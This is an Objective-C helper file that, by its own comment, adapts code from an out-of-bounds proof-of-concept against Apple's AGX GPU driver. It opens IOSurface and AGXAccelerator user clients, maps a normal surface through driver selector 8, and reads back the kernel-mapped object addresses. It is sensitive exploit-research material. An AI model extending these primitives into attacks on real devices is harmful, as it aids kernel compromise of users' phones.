#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <string.h>
#import <stdlib.h>

#import "agx_helper.h"

/*
 * Transplanted from murk-sus/F1OOB-PoC (main.m):
 *   create_surface()  - IOSurfaceRoot selector 0, in-band XML
 *   agx_map()         - AGXAccelerator selector 8, type 0x82
 *   [AGXOBJ] reader   - mach_vm_read_overwrite
 *
 * The only changes are: service-name list includes "AGXAccelerator" first
 * (the iOS 26 A16 name), a fixed normal 64x64 BGRA surface, and values are
 * returned to Swift instead of printed.
 */

static uint32_t rd32(const void *p) { uint32_t v; memcpy(&v, p, 4); return v; }
static uint64_t rd64(const void *p) { uint64_t v; memcpy(&v, p, 8); return v; }

static io_connect_t g_surfaceConn = 0;
static io_connect_t g_agxConn = 0;

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "</dict></plist>\n";
}

static uint32_t create_surface(io_connect_t conn, NSString *xml) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;
    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    size_t isz = 0xc68;
    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    uint32_t sid = isz >= 0x1c ? rd32(info + 0x18) : 0;
    free(info);
    return kr == KERN_SUCCESS ? sid : 0;
}

int agx_open_map(uint64_t *gpuVA, uint64_t *span, uint64_t *objVA, uint32_t *acOut) {
    if (!gpuVA || !span || !objVA || !acOut) return 0;
    *gpuVA = 0; *span = 0; *objVA = 0; *acOut = 0;

    if (!g_surfaceConn) {
        io_service_t surf = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                        IOServiceMatching("IOSurfaceRoot"));
        if (!surf) return 0;
        kern_return_t kr = IOServiceOpen(surf, mach_task_self(), 0, &g_surfaceConn);
        IOObjectRelease(surf);
        if (kr != KERN_SUCCESS) { g_surfaceConn = 0; return 0; }
    }
    uint32_t sid = create_surface(g_surfaceConn, normal_xml());
    if (!sid) return 0;

    if (!g_agxConn) {
        const char *names[] = {
            "AGXAccelerator",
            "AGXAcceleratorG15P",
            "AGXAcceleratorG14P",
            "AGXAcceleratorG13P",
            "AGXAcceleratorG16P",
        };
        io_service_t agx = 0;
        for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++) {
            agx = IOServiceGetMatchingService(kIOMasterPortDefault,
                                              IOServiceMatching(names[i]));
            if (agx) break;
        }
        if (!agx) return 0;
        kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &g_agxConn);
        IOObjectRelease(agx);
        if (kr != KERN_SUCCESS) { g_agxConn = 0; return 0; }
    }

    uint8_t in[0x100];
    uint8_t out[0x1000];
    memset(in, 0, sizeof(in));
    memset(out, 0, sizeof(out));
    *(uint32_t *)(in + 0x00) = 0x82;  /* resource type */
    *(uint32_t *)(in + 0x34) = 0;
    *(uint32_t *)(in + 0x38) = sid;
    *(uint32_t *)(in + 0x3c) = 0;
    size_t osz = sizeof(out);
    kern_return_t kr = IOConnectCallMethod(g_agxConn, 8, NULL, 0,
                                           in, sizeof(in), NULL, NULL,
                                           out, &osz);
    if (kr != KERN_SUCCESS) return 0;

    *gpuVA = rd64(out + 0x00);
    *span  = rd64(out + 0x28);
    *objVA = rd64(out + 0x10);
    *acOut = (uint32_t)g_agxConn;
    return 1;
}

int agx_read_obj(uint64_t va, void *buf, size_t len) {
    if (!va || !buf || !len) return 0;
    mach_vm_size_t sz = len;
    kern_return_t kr = mach_vm_read_overwrite(mach_task_self(),
                                              (mach_vm_address_t)va, len,
                                              (mach_vm_address_t)buf, &sz);
    return kr == KERN_SUCCESS;
}

void agx_close(uint32_t ac) {
    (void)ac;
    if (g_agxConn) { IOServiceClose(g_agxConn); g_agxConn = 0; }
    if (g_surfaceConn) { IOServiceClose(g_surfaceConn); g_surfaceConn = 0; }
}
